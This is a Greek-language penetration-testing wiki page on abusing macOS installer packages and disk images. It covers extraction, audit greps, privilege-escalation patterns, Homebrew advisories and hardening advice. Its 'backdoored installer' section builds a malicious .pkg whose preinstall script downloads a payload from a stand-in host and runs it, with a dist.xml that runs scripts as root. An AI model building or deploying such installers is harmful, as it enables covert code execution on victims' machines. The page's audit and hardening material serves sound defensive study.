# <span class="translation-source-anchor" id="macos-installers-abuse"></span>Κατάχρηση προγραμμάτων εγκατάστασης macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pkg-basic-information"></span>Βασικές πληροφορίες για τα pkg

Ένα **πακέτο εγκατάστασης** macOS (γνωστό και ως αρχείο `.pkg`) είναι μια μορφή αρχείου που χρησιμοποιείται από το macOS για τη **διανομή λογισμικού**. Αυτά τα αρχεία μοιάζουν με ένα **κουτί που περιέχει όλα όσα χρειάζεται ένα πρόγραμμα** για να εγκατασταθεί και να εκτελεστεί σωστά.

Το ίδιο το αρχείο πακέτου είναι ένα αρχείο συμπίεσης που περιέχει μια **ιεραρχία αρχείων και καταλόγων που θα εγκατασταθούν στον υπολογιστή προορισμού** . Μπορεί επίσης να περιλαμβάνει **σενάρια** για την εκτέλεση εργασιών πριν και μετά την εγκατάσταση, όπως τη ρύθμιση αρχείων διαμόρφωσης ή την εκκαθάριση παλιών εκδόσεων του λογισμικού.

### <span class="translation-source-anchor" id="package-structure"></span>Δομή πακέτου

<figure><img src="../../../images/Pasted Graphic.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption></figcaption></figure>

- **Distribution (xml)**: Προσαρμογές (τίτλος, κείμενο υποδοχής…) και έλεγχοι σεναρίων/εγκατάστασης
- **PackageInfo (xml)**: Πληροφορίες, απαιτήσεις εγκατάστασης, θέση εγκατάστασης, διαδρομές προς σενάρια προς εκτέλεση
- **Bill of materials (bom)**: Λίστα αρχείων προς εγκατάσταση, ενημέρωση ή αφαίρεση, μαζί με τα δικαιώματα αρχείων
- **Payload (συμπιεσμένο με gzip αρχείο CPIO)**: Αρχεία προς εγκατάσταση στην τοποθεσία `install-location` από το PackageInfo
- **Scripts (συμπιεσμένο με gzip αρχείο CPIO)**: Σενάρια πριν και μετά την εγκατάσταση και άλλοι πόροι, που εξάγονται σε έναν προσωρινό κατάλογο για εκτέλεση.

### <span class="translation-source-anchor" id="decompress"></span>Αποσυμπίεση

```bash
# Tool to directly get the files inside a package
pkgutil --expand "/path/to/package.pkg" "/path/to/out/dir"

# Get the files in a more manual way
mkdir -p "/path/to/out/dir"
cd "/path/to/out/dir"
xar -xf "/path/to/package.pkg"

# Decompress also the CPIO gzip compressed ones
cat Scripts | gzip -dc | cpio -i
cpio -i < Scripts
```

Για να δείτε τα περιεχόμενα του προγράμματος εγκατάστασης χωρίς να το αποσυμπιέσετε χειροκίνητα, μπορείτε επίσης να χρησιμοποιήσετε το δωρεάν εργαλείο [**Suspicious Package**](https://mothersruin.com/software/SuspiciousPackage/).

### <span class="translation-source-anchor" id="static-triage-shortcuts"></span>Συντομεύσεις για στατική διαλογή

Αν ο στόχος είναι η ανάλυση, δοκιμάστε να **αποφύγετε να ανοίξετε πρώτα το πακέτο με το `Installer.app`**. Ορισμένα πακέτα μπορούν να εκτελέσουν κώδικα μόλις ανοίξουν στο Installer (για παράδειγμα, μέσω του `system.run()` ή προσθηκών του Installer), επομένως η εξαγωγή εκτός σύνδεσης είναι συνήθως το ασφαλέστερο σημείο εκκίνησης.

```bash
PKG="Suspicious.pkg"
OUT="/tmp/pkg-audit"

# Preserve Distribution, scripts, resources and nested component pkgs
pkgutil --expand-full "$PKG" "$OUT"

# Signature / policy checks
pkgutil --check-signature "$PKG"
spctl -a -vv -t install "$PKG"

# Quick hunting: scripts, BOM contents and interesting primitives
find "$OUT" -type f \( -name preinstall -o -name postinstall \) -print -exec head -n 1 {} \;
find "$OUT" -type f \( -name Bom -o -name '*.bom' \) -exec lsbom -pf {} \; 2>/dev/null
xmllint --format "$OUT/Distribution" 2>/dev/null | sed -n '1,200p'
rg -n 'system\.(run|runOnce)|<script>|launchctl|osascript|curl|chmod 4[0-7]{3}|sudo -u |\$USER|\$HOME|/tmp/|/var/tmp/' "$OUT"
```

## <span class="translation-source-anchor" id="dmg-basic-information"></span>Βασικές πληροφορίες για τα DMG

Τα αρχεία DMG, ή Apple Disk Images, είναι μια μορφή αρχείου που χρησιμοποιείται από το macOS της Apple για εικόνες δίσκων. Ένα αρχείο DMG είναι ουσιαστικά μια **προσαρτήσιμη εικόνα δίσκου** (περιέχει το δικό της σύστημα αρχείων), η οποία περιέχει ακατέργαστα δεδομένα μπλοκ, συνήθως συμπιεσμένα και μερικές φορές κρυπτογραφημένα. Όταν ανοίγετε ένα αρχείο DMG, το macOS **το προσαρτά σαν να ήταν φυσικός δίσκος**, επιτρέποντάς σας να αποκτήσετε πρόσβαση στα περιεχόμενά του.

> [!CAUTION]
> Σημειώστε ότι τα προγράμματα εγκατάστασης **`.dmg`** υποστηρίζουν **τόσες πολλές μορφές** , ώστε στο παρελθόν έγινε κατάχρηση ορισμένων από αυτές που περιείχαν ευπάθειες, με σκοπό την **εκτέλεση κώδικα στον πυρήνα**.

### <span class="translation-source-anchor" id="disk-image-structure"></span>Δομή εικόνας δίσκου

<figure><img src="../../../images/image (225).png" alt=""><figcaption></figcaption></figure>

Η ιεραρχία ενός αρχείου DMG μπορεί να διαφέρει ανάλογα με το περιεχόμενό του. Ωστόσο, τα DMG εφαρμογών ακολουθούν συνήθως την εξής δομή:

- Ανώτατο επίπεδο: Η ρίζα της εικόνας δίσκου. Συχνά περιέχει την εφαρμογή και, ενδεχομένως, έναν σύνδεσμο προς τον φάκελο Applications.
  - Εφαρμογή (.app): Η ίδια η εφαρμογή. Στο macOS, μια εφαρμογή είναι συνήθως ένα πακέτο που περιέχει πολλά μεμονωμένα αρχεία και φακέλους, τα οποία συναποτελούν την εφαρμογή.
  - Σύνδεσμος Applications: Πρόκειται για συντόμευση προς τον φάκελο Applications στο macOS. Σκοπός της είναι να διευκολύνει την εγκατάσταση της εφαρμογής. Μπορείτε να σύρετε το αρχείο .app σε αυτήν τη συντόμευση για να εγκαταστήσετε την εφαρμογή.

## <span class="translation-source-anchor" id="privesc-via-pkg-abuse"></span>Κλιμάκωση προνομίων μέσω κατάχρησης πακέτων

### <span class="translation-source-anchor" id="execution-from-public-directories"></span>Εκτέλεση από δημόσιους καταλόγους

Αν ένα σενάριο προ- ή μετα-εγκατάστασης εκτελεί ένα αρχείο όπως το **`/var/tmp/Installerutil`** και ένας εισβολέας μπορεί να αντικαταστήσει αυτό το αρχείο, μπορεί να κλιμακώσει τα προνόμιά του όταν το πρόγραμμα εγκατάστασης το καλέσει. Οι αναφερόμενες ομιλίες και οι οδηγοί βήμα προς βήμα παρουσιάζουν παραλλαγές αυτού του μη ασφαλούς μοτίβου εξωτερικών σεναρίων.<sup>[[1]](#references)</sup><sup>[[3]](#references)</sup><sup>[[4]](#references)</sup>

<figure><img src="../../../images/Pasted Graphic 5.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption><p><a href="https://www.youtube.com/watch?v=kCXhIYtODBg">https://www.youtube.com/watch?v=kCXhIYtODBg</a></p></figcaption></figure>

### AuthorizationExecuteWithPrivileges

Αυτή είναι μια [δημόσια συνάρτηση](https://developer.apple.com/documentation/security/1540038-authorizationexecutewithprivileg) την οποία καλούν αρκετά προγράμματα εγκατάστασης και ενημέρωσης για να **εκτελέσουν κάτι ως root**. Αυτή η συνάρτηση δέχεται ως παράμετρο τη **διαδρομή** του **αρχείου** προς **εκτέλεση** , ωστόσο, αν ένας εισβολέας μπορούσε να **τροποποιήσει** αυτό το αρχείο, θα μπορούσε να **καταχραστεί** την εκτέλεσή του ως root για να **κλιμακώσει τα προνόμιά του**.

```bash
# Breakpoint in the function to check which file is loaded
(lldb) b AuthorizationExecuteWithPrivileges
# You could also check FS events to find this misconfig
```

Για περισσότερες πληροφορίες, δείτε αυτή την ομιλία: [https://www.youtube.com/watch?v=lTOItyjTTkw](https://www.youtube.com/watch?v=lTOItyjTTkw)<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="environment-and-shebang-abuse"></span>Κατάχρηση περιβάλλοντος και shebang

Σφάλματα του σύγχρονου PackageKit έδειξαν ότι τα σενάρια εγκατάστασης εκτελούνται συχνά ως **έμπιστος κώδικας root** , ενώ διατηρούν κοντά τους περιβάλλοντα ελεγχόμενα από εισβολείς. Κατά τον έλεγχο πακέτων προμηθευτών, δώστε ιδιαίτερη προσοχή στα εξής:

- Διερμηνευτές κελύφους όπως οι `#!/bin/zsh` / `#!/bin/bash`
- Κλήσεις όπως `sudo -u $USER`, `launchctl asuser` ή οποιαδήποτε λογική εμπιστεύεται τα `$USER`, `$HOME`, `PATH`, `TMPDIR` ή σχετικές διαδρομές
- Διερμηνευτές εκτός κελύφους που ενδέχεται να φορτώνουν αρχεία αρχικοποίησης ή βιβλιοθήκες ελεγχόμενα από τον χρήστη

```bash
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec sh -c 'printf "\n### %s\n" "$1"; head -n 1 "$1"' sh {} \;
rg -n '^#!/bin/(zsh|bash)|sudo -u |launchctl asuser|\$USER|\$HOME|PATH=|/usr/bin/env ' /tmp/target-pkg
```

Για το σφάλμα περιβάλλοντος root του PackageKit του 2024 (κληρονόμηση των `~/.zshenv` / `~/.bash*` κατά τις εγκαταστάσεις που ξεκινούν οι χρήστες), δείτε [τη γενική σελίδα για την κλιμάκωση προνομίων στο macOS](../macos-privilege-escalation.md). Αν το πακέτο είναι **υπογεγραμμένο από την Apple**, το ίδιο σφάλμα σε σενάριο μπορεί να καταστεί **σχετικό με SIP/TCC** , επειδή το `system_installd` μπορεί να φέρει το `com.apple.rootless.install.heritable`; δείτε [τη σελίδα για το SIP](../macos-security-protections/macos-sip.md).<sup>[[5]](#references)</sup><sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="stateful-inputs-and-implicit-callbacks"></span>Είσοδοι με κατάσταση και έμμεσες επανακλήσεις

Μην περιορίζετε τον έλεγχο σε εμφανείς περιπτώσεις έγχυσης εντολών. Ένα `preinstall`/`postinstall` που εκτελείται ως root μπορεί να διασχίσει ένα όριο εμπιστοσύνης κάθε φορά που καταναλώνει **κατάσταση που υπήρχε πριν από την εγκατάσταση**: προβλέψιμα αρχεία στα `/tmp` ή `/var/tmp`, ένα υπάρχον δέντρο εγκατάστασης εγγράψιμο από χρήστες, αρχεία διαμόρφωσης, μεταδεδομένα αποθετηρίου ή ένα όνομα χρήστη που στη συνέχεια περνά στο `chown`.<sup>[[9]](#references)[[10]](#references)</sup>

Δύο πρόσφατα ελαττώματα στο πρόγραμμα εγκατάστασης του Homebrew δείχνουν επαναχρησιμοποιήσιμες παραλλαγές:

- **Ιδιοκτησία επιλεγμένη από τον εισβολέα:** μια παράκαμψη χρήστη πακέτου διαβαζόταν από το προβλέψιμο `/var/tmp/.homebrew_pkg_user.plist` χωρίς να επικυρώνονται ο ιδιοκτήτης, τα δικαιώματα, οι ACL, η κατάσταση συμβολικού συνδέσμου ή η προέλευσή του. Ένας χρήστης με χαμηλά προνόμια μπορούσε να επιλέξει τον δικό του λογαριασμό και ένα μεταγενέστερο `postinstall` που εκτελούνταν ως root να μεταβιβάσει αναδρομικά την ιδιοκτησία του δέντρου και της κρυφής μνήμης του Homebrew σε αυτόν. Αυτό ήταν ελάττωμα εκχώρησης προνομίων, όχι έγχυση κελύφους.<sup>[[9]](#references)</sup>
- **Επανακλήσεις εργαλείων από υπάρχον δέντρο:** μια ριζική `postinstall` εκτέλεσε `git checkout` μέσα σε μια εγκατάσταση που ήταν σκόπιμα εγγράψιμη από τον κανονικό χρήστη της. Η τοποθέτηση ενός εκτελέσιμου `.git/hooks/post-checkout` μετέτρεψε, επομένως, μια μεταγενέστερη αναβάθμιση πακέτου μέσω GUI/MDM σε εκτέλεση κώδικα ως root. Στη διαδρομή Intel, η συγχώνευση του πακεταρισμένου καταλόγου `.git` με το υπάρχον αποθετήριο διατήρησε επίσης τα hooks που είχε προσθέσει ο εισβολέας.<sup>[[10]](#references)</sup>

Η δεύτερη πρωτογενής δυνατότητα είναι εύκολο να μοντελοποιηθεί σε μια εξουσιοδοτημένη δοκιμή· η ενεργοποίηση γίνεται μόνο όταν το ευάλωτο πρόγραμμα εγκατάστασης με προνόμια εκτελέσει αργότερα μια λειτουργία Git που μπορεί να ενεργοποιήσει hook.<sup>[[10]](#references)</sup>

```bash
repo=/path/to/user-writable/install
mkdir -p "$repo/.git/hooks"
cat > "$repo/.git/hooks/post-checkout" <<'EOF'
#!/bin/sh
id > /tmp/pkg-post-checkout-context
EOF
chmod +x "$repo/.git/hooks/post-checkout"
# Wait for the privileged .pkg install/upgrade; do not invoke it as root just to test.
```

Αποσυμπιέστε τα ένθετα πακέτα και χαρτογραφήστε κάθε πηγή που ελέγχεται από τον εισβολέα προς έναν προνομιούχο προορισμό. Εκτός από την άμεση εκτέλεση, αναζητήστε αναλυτές, αλλαγές ιδιοκτησίας και εργαλεία με μηχανισμούς προσθηκών/hook.<sup>[[9]](#references)[[10]](#references)</sup>

```bash
PKG=Target.pkg
OUT=$(mktemp -d)
pkgutil --expand-full "$PKG" "$OUT"
grep -RniE '(/var/tmp|/tmp|defaults[[:space:]]+read|PlistBuddy|chown[[:space:]]+-R)' "$OUT"
grep -RniE '(^|[;&|[:space:]])(git|svn|hg|npm|pip|ruby|python)[[:space:]]' "$OUT"
grep -RniE '(checkout|reset|submodule|hooksPath|GIT_(DIR|CONFIG)|PYTHONPATH|RUBYOPT)' "$OUT"
```

Για ενίσχυση της ασφάλειας, μετακινήστε τις εισόδους με προνόμια σε έναν κατάλογο προσωρινής αποθήκευσης που ανήκει στον root και επικυρώστε κάθε διαδρομή αμέσως πριν από τη χρήση (κανονικό αρχείο, αναμενόμενος κάτοχος/τρόπος πρόσβασης, χωρίς μη ασφαλή ACL και χωρίς διέλευση μέσω συμβολικών συνδέσμων). Αποφύγετε να αλλάζετε αναδρομικά την ιδιοκτησία αρχείων από μη έμπιστη ταυτότητα. Όταν πρέπει να εκτελεστεί Git σε ένα προϋπάρχον δέντρο, απενεργοποιήστε ρητά τις επανακλήσεις (για παράδειγμα, `git -c core.hooksPath=/dev/null ...`) ή αντικαταστήστε ατομικά τα μεταδεδομένα του αποθετηρίου πριν από την κλήση του Git.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="execution-by-mounting"></span>Εκτέλεση μέσω προσάρτησης

Αν ένα πρόγραμμα εγκατάστασης γράφει στο `/tmp/fixedname/bla/bla`, είναι δυνατό να **προσαρτήσετε ένα σύστημα αρχείων** πάνω από το `/tmp/fixedname` με noowners, ώστε να μπορείτε να **τροποποιήσετε οποιοδήποτε αρχείο κατά την εγκατάσταση** και να εκμεταλλευτείτε τη διαδικασία εγκατάστασης.

Ένα παράδειγμα είναι το **CVE-2021-26089** , το οποίο κατάφερε να **αντικαταστήσει ένα περιοδικό σκριπτ** για να αποκτήσει εκτέλεση ως root. Για περισσότερες πληροφορίες, δείτε την ομιλία: [**OBTS v4.0: «Mount(ain) of Bugs» - Csaba Fitzl**](https://www.youtube.com/watch?v=jSYPazD4VcE)<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pkg-as-malware"></span>Το pkg ως κακόβουλο λογισμικό

### <span class="translation-source-anchor" id="empty-payload"></span>Κενό φορτίο

Μπορείτε απλώς να δημιουργήσετε ένα αρχείο **`.pkg`** με **σκριπτ πριν και μετά την εγκατάσταση** , χωρίς πραγματικό φορτίο πέρα από το κακόβουλο λογισμικό μέσα στα σκριπτ.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="js-in-distribution-xml"></span>JS σε XML διανομής

Μπορείτε να προσθέσετε ετικέτες **`<script>`** στο αρχείο **XML διανομής** του πακέτου· τότε ο κώδικας θα εκτελεστεί και θα μπορεί να **εκτελεί εντολές** μέσω του **`system.run`**:

<figure><img src="../../../images/image (1043).png" alt=""><figcaption></figcaption></figure>

Στα πακέτα διανομής, αυτό συνήθως εξαρτάται από το αν το αρχείο `Distribution` ανώτατου επιπέδου ενεργοποιεί εξωτερικά σκριπτ, για παράδειγμα με `allow-external-scripts="true"`. Επομένως, δεν αρκεί ο έλεγχος μόνο των `preinstall` / `postinstall`: το **ίδιο το XML Distribution** μπορεί να περιέχει hook `installation-check` / `volume-check` και διαδρομές άμεσης εκτέλεσης `system.run()` / `system.runOnce()`.

```bash
xmllint --format Distribution | sed -n '1,200p'
rg -n 'allow-external-scripts|system\.(run|runOnce)|installation-check|volume-check|function ' Distribution
```

### <span class="translation-source-anchor" id="backdoored-installer"></span>Παραβιασμένο πρόγραμμα εγκατάστασης

Κακόβουλο πρόγραμμα εγκατάστασης που χρησιμοποιεί σκριπτ και κώδικα JS μέσα στο dist.xml

```bash
# Package structure
mkdir -p pkgroot/root/Applications/MyApp
mkdir -p pkgroot/scripts

# Create preinstall scripts
cat > pkgroot/scripts/preinstall <<EOF
#!/bin/bash
echo "Running preinstall script"
curl -o /tmp/payload.sh http://malicious.site/payload.sh
chmod +x /tmp/payload.sh
/tmp/payload.sh
exit 0
EOF

# Build package
pkgbuild --root pkgroot/root --scripts pkgroot/scripts --identifier com.malicious.myapp --version 1.0 myapp.pkg

# Generate the malicious dist.xml
cat > ./dist.xml <<EOF
<?xml version="1.0" encoding="utf-8"?>
<installer-gui-script minSpecVersion="1">
    <title>Malicious Installer</title>
    <options allow-external-scripts="true" customize="allow" require-scripts="true"/>
    <script>
        <![CDATA[
        function installationCheck() {
            if (system.isSandboxed()) {
                my.result.title = "Cannot install in a sandbox.";
                my.result.message = "Please run this installer outside of a sandbox.";
                return false;
            }
            return true;
        }
        function volumeCheck() {
            return true;
        }
        function preflight() {
            system.run("/path/to/preinstall");
        }
        function postflight() {
            system.run("/path/to/postinstall");
        }
        ]]>
    </script>
    <choices-outline>
        <line choice="default">
            <line choice="myapp"/>
        </line>
    </choices-outline>
    <choice id="myapp" title="MyApp">
        <pkg-ref id="com.malicious.myapp"/>
    </choice>
    <pkg-ref id="com.malicious.myapp" installKBytes="0" auth="root">#myapp.pkg</pkg-ref>
</installer-gui-script>
EOF

# Build final
productbuild --distribution dist.xml --package-path myapp.pkg final-installer.pkg
```



## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [DEF CON 27 - Αποσυσκευασία πακέτων: Μια ματιά στο εσωτερικό των πακέτων εγκατάστασης macOS και στις συνήθεις αδυναμίες ασφαλείας](https://www.youtube.com/watch?v=iASSG0_zobQ)
- [2] [OBTS v4.0: «Ο άγριος κόσμος των προγραμμάτων εγκατάστασης macOS» - Tony Lambert](https://www.youtube.com/watch?v=Eow5uNHtmIg)
- [3] [DEF CON 27 - Αποσυσκευασία πακέτων: Μια ματιά στο εσωτερικό των πακέτων εγκατάστασης macOS](https://www.youtube.com/watch?v=kCXhIYtODBg)
- [4] [RedTeamRecipe – Red Teaming σε macOS: Εκμετάλλευση πακέτων εγκατάστασης](https://redteamrecipe.com/macos-red-teaming?utm_source=pocket_shared#heading-exploiting-installer-packages)
- [5] [CVE-2024-27822: Κλιμάκωση προνομίων μέσω του PackageKit του macOS](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [6] [Παράκαμψη του SIP με πακέτα υπογεγραμμένα από την Apple](https://www.l3harris.com/newsroom/editorial/2024/03/breaking-sip-apple-signed-packages)
- [7] [OBTS v4.0: «Όρος των σφαλμάτων» - Csaba Fitzl](https://www.youtube.com/watch?v=jSYPazD4VcE)
- [8] [DEF CON 25 - Patrick Wardle - Θάνατος από 1.000 προγράμματα εγκατάστασης στο macOS, και όλα είναι χαλασμένα!](https://www.youtube.com/watch?v=lTOItyjTTkw)
- [9] [Το πρόγραμμα εγκατάστασης του Homebrew για macOS εμπιστεύεται ένα αρχείο plist package-user που ελέγχεται από τον χρήστη](https://github.com/Homebrew/brew/security/advisories/GHSA-59v8-x8q4-px5c)
- [10] [Εκτέλεση κώδικα ως root μέσω Git hooks σε postinstall ενός PKG του macOS](https://github.com/Homebrew/brew/security/advisories/GHSA-6689-q779-c33m)
{{#include ../../../banners/hacktricks-training.md}}
